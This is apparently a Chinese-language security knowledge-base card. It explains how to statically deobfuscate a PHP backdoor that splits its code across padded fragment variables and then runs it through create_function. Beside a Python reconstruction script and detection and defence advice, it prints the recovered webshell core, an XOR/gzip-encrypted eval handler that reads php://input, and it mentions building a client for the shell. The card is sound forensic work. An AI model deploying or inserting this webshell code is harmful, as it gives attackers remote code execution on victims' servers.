---
id: code-analysis-reverse-obfuscation-php-strreplace-padding-concat-create-function
title: PHP 变量分片 + str_replace 填充噪声的预置后门静态还原：重组 create_function 加密马源码
type: scenario
domain: code-analysis
path: code-analysis/reverse/obfuscation
technique: php-strreplace-padding-variable-concat-create-function-unwrap
tags:
- php
- obfuscation
- webshell
- backdoor
- create-function
- str-replace
- deobfuscation
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1265
  verified_at: '2026-12-14T18:31:11+08:00'
  notes: 已对照原文核对：片段变量与 }> 噪声、str_replace 拼接顺序、create_function sink、还原后的 XOR+gzip 加密马协议均与原文一致；未动态执行样本验证还原结果。
url: /docs/code-analysis/reverse/obfuscation/code-analysis-reverse-obfuscation-php-strreplace-padding-concat-create-function/
draft: false
kb_aliases:
- PHP 变量拼接后门还原
- str_replace 填充噪声去混淆
- create_function 后门
- 预置加密 webshell 源码还原
- D盾 内藏变量函数后门
---

## 一句话结论

PHP 后门可以把源码切成多个片段变量、每段插入固定噪声（如 `}>`），再用 `str_replace` 去噪后按固定顺序拼接，并把执行函数名拆成 `cCreaCteC_fCuCCnction` 这类可还原形式，最后 `create_function('', $q)` 动态执行；不需要运行样本，按源码中的拼接顺序和替换规则用 Python/PHP 静态复现字符串运算，即可还原出完整的后门源码与加密通信协议。

## 原理

- 混淆结构：片段变量（示例中为 `$L/$g/$l/$Z/$r/$h/$o`）各保存一段代码，段内随机插入 `}>`；`$q = str_replace('}>','', $L.$g.$l.$Z.$r.$h.$o)` 得到真正要执行的代码；`$s = str_replace('C','','cCreaCteC_fCuCCnction')` 得到 `create_function`；`$I = $s('', $q); $I();` 即 `create_function('', $q)` 后立即调用。
- 为什么用 create_function：`create_function($args, $body)` 把 `$body` 当作函数体编译执行，效果等价于匿名函数/eval；它在 PHP 7.2 弃用、8.0 移除，因此这类后门多见于 PHP 5.x/7.1 的老应用。
- 为什么能静态还原：拼接、`str_replace`、变量赋值都是确定性字符串操作，参数全部在同一文件内，不依赖运行时数据；用 Python 复现同样的字符串运算即可，不需要 include/执行样本，避免触发后门的反连、写文件或反调试行为。
- 扫描器视角：D盾 等静态查杀会把这种形态标为“内藏变量函数后门”（create_function/assert 藏在变量拼接与字符替换之后），但报告只给出文件与级别，仍需人工还原才能得到协议。
- 还原后的典型载荷：XOR+Base64+gzip 加密马——用 `$kh`/`$kf` 标记从 `php://input` 取密文，`base64_decode` → 与 `$k` 循环异或 → `gzuncompress` → `eval`；回显再 `base64_encode(x(gzcompress($o)))` 并用 `$p$kh...$kf` 包裹。
- 关键点：拼接顺序必须严格按源码表达式（示例为 `$L.$g.$l.$Z.$r.$h.$o`），不能按变量定义顺序；噪声替换可能有多层，需逐层执行。

## 触发条件

- 拿到可疑 PHP 文件（源码包、Web 目录、镜像、备份），出现大量短变量赋值 + 单/双字符 `str_replace` + `create_function`/`assert`/`eval` 动态调用。
- 拼接与替换参数都是文件内常量，不依赖运行时环境或外部密钥。
- 文件为 PHP 5.x/7.1 兼容代码（`create_function` 尚未移除）。
- 需要判断后门用途、还原通信协议，或构造客户端做授权验证。

## 利用步骤

1. 定位执行 sink：搜索 `create_function`、`assert`、`eval`、`preg_replace` 的 `/e`、`call_user_func`，找到最终调用形式（如 `$I=$s('',$q); $I();`）。
2. 回溯 `$s` 与 `$q` 的定义：`$s` 由 `str_replace` 从打散的函数名还原，`$q` 由多个片段变量按固定顺序拼接后再 `str_replace` 去噪。
3. 按拼接表达式顺序抄出片段字符串，在 Python 或 PHP CLI 中复现 `str_replace`（不要 include/执行样本文件），得到 `$q`。
4. 阅读 `$q`：识别加密马协议（标记、密钥、编码/压缩顺序、回显格式），必要时按协议构造客户端。
5. 若样本还有外层（gzinflate/base64/strtr），先解外层，再重复上述步骤。
6. 校验还原结果：检查 `$q` 中 if/function/eval 结构是否完整、括号是否配平，并与扫描器告警位置对照。

## PoC

最小还原骨架（把源码中的常量抄入字典，按拼接顺序执行替换）：

```python
frags = {"L": "...", "g": "...", "l": "...", "Z": "...", "r": "...", "h": "...", "o": "..."}
order = ["L", "g", "l", "Z", "r", "h", "o"]       # 以源码中 $q = $L.$g.$l.$Z.$r.$h.$o 为准
q = "".join(frags[k] for k in order).replace("}>", "")
s = "cCreaCteC_fCuCCnction".replace("C", "")       # -> create_function
print(s)   # create_function
print(q)   # 还原出的后门源码
```

还原后的后门核心（结构示意）：

```php
if (@preg_match("/$kh(.+)$kf/", @file_get_contents("php://input"), $m) == 1) {
    @ob_start();
    @eval(@gzuncompress(@x(@base64_decode($m[1]), $k)));
    $o = @ob_get_contents(); @ob_end_clean();
    print("$p$kh" . @base64_encode(@x(@gzcompress($o), $k)) . "$kf");
}
```

## 变体与关联

- 变体：噪声替换换成单字符 `str_replace`、`str_rot13`、多层 base64、变量变量 `$$`、数组下标拼接；执行 sink 换成 `assert`、`preg_replace /e`、`call_user_func`。
- 关联：[[code-analysis-reverse-obfuscation-php-gzinflate-strtr-base64-unwrap]]（另一种外层 gzinflate+strtr+base64 混淆壳的静态还原）。
- 关联：[[defense-forensics-custom-xor-gzip-php-webshell-traffic]]（还原出的 XOR+Base64+gzip 马的流量解密与客户端构造；本卡聚焦源码去混淆）。
- 边界：若片段由运行时数据生成、密钥来自外部配置，或样本被 ionCube/SG 等扩展加密，静态还原不完整，需要动态调试或先脱壳。

## 检测与防御

- 检测：静态扫描 `create_function`/`assert`/`eval` 与 `str_replace` 拼接组合；D盾/河马等查杀；关注大量短变量拼接和固定噪声字符；对 webroot 做文件完整性监控。
- 防御：删除后门文件并排查同批写入；升级 PHP 8+ 只能消除该 sink，不替代查杀；禁止 Web 目录写权限；对源码包/第三方代码做 diff 与哈希校验。
